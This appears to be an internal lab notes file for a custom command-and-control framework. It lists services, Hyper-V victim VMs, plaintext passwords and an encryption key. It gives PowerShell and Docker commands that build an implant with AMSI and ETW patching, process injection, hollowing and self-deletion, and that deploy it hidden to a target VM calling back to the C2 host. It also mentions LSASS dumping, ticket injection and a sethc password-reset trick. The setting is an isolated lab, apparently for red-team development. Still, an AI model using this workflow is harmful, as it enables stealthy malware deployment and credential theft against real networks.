# DungeonMaster Lab — Credentials & Infrastructure

## DM C2 Stack

| Service | URL | Notes |
|---------|-----|-------|
| C2 listener | https://localhost:4443 | TLS, self-signed |
| API | http://localhost:8080 | REST, no TLS |
| UI | http://localhost:3000 | React dev server |

**API auth:** `admin / Mr.president2009`

---

## Hyper-V Lab VMs

| VM Name | Role | OS |
|---------|------|----|
| DM-TARGET01 | Victim workstation | Windows 10/11 |
| DM-DC01 | Domain controller | Windows Server |

**Virtual switch:** `Default Switch` (Hyper-V built-in NAT)
**Host IP on Default Switch:** `172.17.80.1` (was 172.30.176.1 — changed 2026-11-07, DHCP reassignment)
**VM IP (TARGET01):** `172.17.83.23` (DHCP; may change on reboot — check `Get-VMNetworkAdapter` or PS Direct)

> **NOTE (2026-10-26):** Switched from DM-Lab switch to Default Switch after GPO-blocked Public firewall
> on DM-Lab prevented inbound TCP. Default Switch has no such restriction and host:4443 is reachable.
> DM-Lab switch and static IPs (10.10.10.x) are no longer in use.

### VM Credentials

| VM | Account | Password | Status |
|----|---------|----------|--------|
| DM-TARGET01 | `.\Administrator` or `TARGET01\Administrator` | `Mr.president2009` | ✅ Verified 2026-10-27 (restored via offline VHD sethc swap after domain cred loss) |
| DM-DC01 | `AMITLAB\Administrator` | `LabAdmin@DC2024!` | ❌ DC01 DELETED — VM no longer exists |

> **CRITICAL: On domain-joined machines, bare `Administrator` resolves to the domain account, not local.**
> Always use `.\Administrator` or `MACHINENAME\Administrator` for local account PS Direct.

**DC01 note:** DC01 has no local SAM — all accounts are domain (AMITLAB.local). Domain admin password: `LabAdmin@DC2024!` (from autounattend.xml, carried through DC promo).

**Domain:** `AMITLAB.local`
**DC hostname:** `DC01.AMITLAB.local`

---

## Registration Key (DM_REG_KEY)

AES-256-GCM pre-shared key baked into agents at build time. Server reads from `.env`.

```
DM_REG_KEY=83f2f0eef4d91ee6ef311ef4938a8bb461410c65e7868b1ec2c34237dd5900d1
```

All zeros = dev/plaintext mode (backward compat). Current key is active in `.env`.

---

## Agent Build

### Via API (preferred — uses working tree source)

```powershell
$resp = Invoke-RestMethod -Uri "http://localhost:8080/api/v1/auth/login" `
    -Method POST -ContentType "application/json" `
    -Body '{"username":"admin","password":"Mr.president2009"}'
$token = $resp.access_token

# Default Switch listener (current lab setup):
# listener_id = "16b58422-914c-45b5-909e-3ebab2127f20" (callback_host=172.30.176.1)
$body = @{
    config = @{
        campaign_id    = "bb4f7228-3dd5-4ec0-aadd-34a502bf923d"
        listener_id    = "16b58422-914c-45b5-909e-3ebab2127f20"
        target_os      = "windows"
        sleep_seconds  = 5
        jitter_pct     = 10
        tls_skip_verify = $true
        sleep_encrypt  = $true
        features       = @("unhook","ppid-spoof","heap-encrypt","stack-spoof","udrl","self-delete","process-hollow","dll-sideload","inject-classic","inject-apc","inject-hollow","inject-hijack","inject-stomp","etw-patch","amsi-patch")
    }
} | ConvertTo-Json -Depth 5

$r = Invoke-RestMethod -Uri "http://localhost:8080/api/v1/builds" `
    -Method POST -ContentType "application/json" `
    -Headers @{Authorization="Bearer $token"} -Body $body
$buildId = $r.id
```

**Listener IDs:**
- `44c2837e-76af-49f3-9753-86e29bb930b5` — Default Switch NEW, callback 172.17.80.1:4443 (**current**)
- `16b58422-914c-45b5-909e-3ebab2127f20` — Default Switch OLD, callback 172.30.176.1:4443 (stale)

### Via Docker (manual)

```powershell
docker context use default

docker build -f infra/docker/Dockerfile.agent `
  --build-arg DM_C2_HOST=172.30.176.1 `
  --build-arg DM_C2_PORT=4443 `
  --build-arg DM_TLS_SKIP_VERIFY=true `
  --build-arg DM_SLEEP_SECS=5 `
  --build-arg DM_REG_KEY=83f2f0eef4d91ee6ef311ef4938a8bb461410c65e7868b1ec2c34237dd5900d1 `
  -t dm-agent:lab .

docker rm -f tmp-dm 2>$null
docker create --name tmp-dm dm-agent:lab
docker cp tmp-dm:/dm-agent.exe C:\dev\DM-clean\Testing-builds\dm-manual.exe
docker rm tmp-dm
```

**Default build args (wrong for lab):** DM_C2_HOST=127.0.0.1, DM_SLEEP_SECS=30 — always override.

**Current agent:** `C:\dev\DM-clean\lab-builds\dm-batch33.exe` — 942592 bytes, built 2026-07-25 (cred/opth cmd runs directly in current session after TGT injection — end-to-end `dir \\DC01.AMITLAB.LOCAL\C$` confirmed).

**C2 server body limit:** `server/internal/api/c2.go:175` — 256MB (was 32MB; LSASS dumps are ~105MB base64).

---

## PS Direct (deploy agent to VM without network)

```powershell
$cred = New-Object System.Management.Automation.PSCredential(
    ".\Administrator",   # .\prefix required on domain-joined VMs for local account
    (ConvertTo-SecureString "Mr.president2009" -AsPlainText -Force)
)

# Transfer binary via base64
$bytes = [IO.File]::ReadAllBytes("C:\tmp\dm-out\dm-agent.exe")
$b64 = [Convert]::ToBase64String($bytes)
Invoke-Command -VMName "DM-TARGET01" -Credential $cred -ScriptBlock {
    param($b64)
    [IO.File]::WriteAllBytes("C:\Windows\Temp\dm.exe", [Convert]::FromBase64String($b64))
    Start-Process "C:\Windows\Temp\dm.exe" -WindowStyle Hidden
} -ArgumentList $b64
```

---

## Quick Auth Token (API)

```powershell
$resp = Invoke-RestMethod -Uri "http://localhost:8080/api/v1/auth/login" `
    -Method POST -ContentType "application/json" `
    -Body '{"username":"admin","password":"Mr.president2009"}'
$resp.access_token | Set-Content C:\tmp\dm_token.txt -NoNewline
```

Token expires — refresh at start of each session before queuing tasks.
